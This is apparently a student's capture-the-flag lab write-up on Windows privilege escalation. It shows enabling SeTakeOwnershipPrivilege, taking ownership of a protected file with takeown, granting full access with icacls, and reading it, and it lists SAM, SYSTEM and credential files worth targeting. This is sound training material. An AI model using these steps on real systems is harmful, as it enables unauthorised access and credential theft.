
```bash
xfreerdp /v:10.129.9.110 /u:'htb-student' /p:'HTB_@cademy_stdnt!'  
```

we see that

```bash
C:\>whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                              State
============================= ======================================== ========
SeTakeOwnershipPrivilege      Take ownership of files or other objects Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                 Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set           Disabled
```

so we see that  se take ownership is disabled

#### Enabling SeTakeOwnershipPrivilege

```bash
PS C:\Tools> Import-Module .\Enable-Privilege.ps1
PS C:\Tools>  .\EnableAllTokenPrivs.ps1
```

let see whether its enable or not

```bash
PS C:\Tools> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                              State
============================= ======================================== =======
SeTakeOwnershipPrivilege      Take ownership of files or other objects Enabled
SeChangeNotifyPrivilege       Bypass traverse checking                 Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set           Enabled

```

so its enabled now

Let's check out our target file to gather a bit more information about it.

```bash
PS C:\takeown> Get-ChildItem -Path 'C:\takeown\flag.txt' | Select Fullname,LastWriteTime,Attributes,@{Name="Owner";Expre
ssion={ (Get-Acl $_.FullName).Owner }}
```

```output
FullName            LastWriteTime        Attributes Owner
--------            -------------        ---------- -----
C:\takeown\flag.txt 6/4/2021 11:24:47 AM    Archive

```

#### Checking File Ownership

We can see that the owner is not shown, meaning that we likely do not have enough permissions over the object to view those details

```bash
PS C:\takeown>  cmd /c dir /q 'C:\takeown'
```

```output

 Directory of C:\takeown

06/04/2021  11:23 AM    <DIR>          WINLPE-SRV01\sccm_svc  .
06/04/2021  11:23 AM    <DIR>          NT SERVICE\TrustedInsta..
06/04/2021  11:24 AM                22 ...                    flag.txt
               1 File(s)             22 bytes
               2 Dir(s)  18,290,401,280 bytes free

```

#### Taking Ownership of the File

Now we can use the [takeown](https://docs.microsoft.com/en-us/windows-server/administration/windows-commands/takeown) Windows binary to change ownership of the file.

```bash
 takeown /f 'C:\takeown\flag.txt'
```

```output
SUCCESS: The file (or folder): "C:\takeown\flag.txt" now owned by user "WINLPE-SRV01\htb-student".
```

#### Confirming Ownership Changed

We can confirm ownership using the same command as before. We now see that our user account is the file owner.

```bash
PS C:\takeown> Get-ChildItem -Path 'C:\takeown\flag.txt' | Select Fullname,LastWriteTime,Attributes,@{Name="Owner";Expression
={ (Get-Acl $_.FullName).Owner }}
```

```output
FullName            LastWriteTime        Attributes Owner
--------            -------------        ---------- -----
C:\takeown\flag.txt 6/4/2021 11:24:47 AM    Archive WINLPE-SRV01\htb-student
```

#### Modifying the File ACL

We may still not be able to read the file and need to modify the file ACL using `icacls` to be able to read it.

```bash
PS C:\takeown> cat 'C:\takeown\flag.txt'
cat : Access to the path 'C:\takeown\flag.txt' is denied.
At line:1 char:1
+ cat 'C:\takeown\flag.txt'
+ ~~~~~~~~~~~~~~~~~~~~~~~~~
    + CategoryInfo          : PermissionDenied: (C:\takeown\flag.txt:String) [Get-Content], UnauthorizedAccessException
    + FullyQualifiedErrorId : GetContentReaderUnauthorizedAccessError,Microsoft.PowerShell.Commands.GetContentCommand

```

so what  r the option Let's grant our user full privileges over the target file.

```bash
PS C:\takeown> icacls 'C:\takeown\flag.txt' /grant htb-student:F
```

now we can read the file

```bash
PS C:\takeown> cat 'C:\takeown\flag.txt'
1m_th3_f1l3_0wn3r_n0W!
```

## When to Use?

#### Files of Interest

```bash
```shell-session
c:\inetpub\wwwwroot\web.config
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
```


We may also come across `.kdbx` KeePass database files, OneNote notebooks, files such as `passwords.*`, `pass.*`, `creds.*`, scripts, other configuration files, virtual hard drive files, and more that we can target to extract sensitive information from to elevate our privileges and further our access.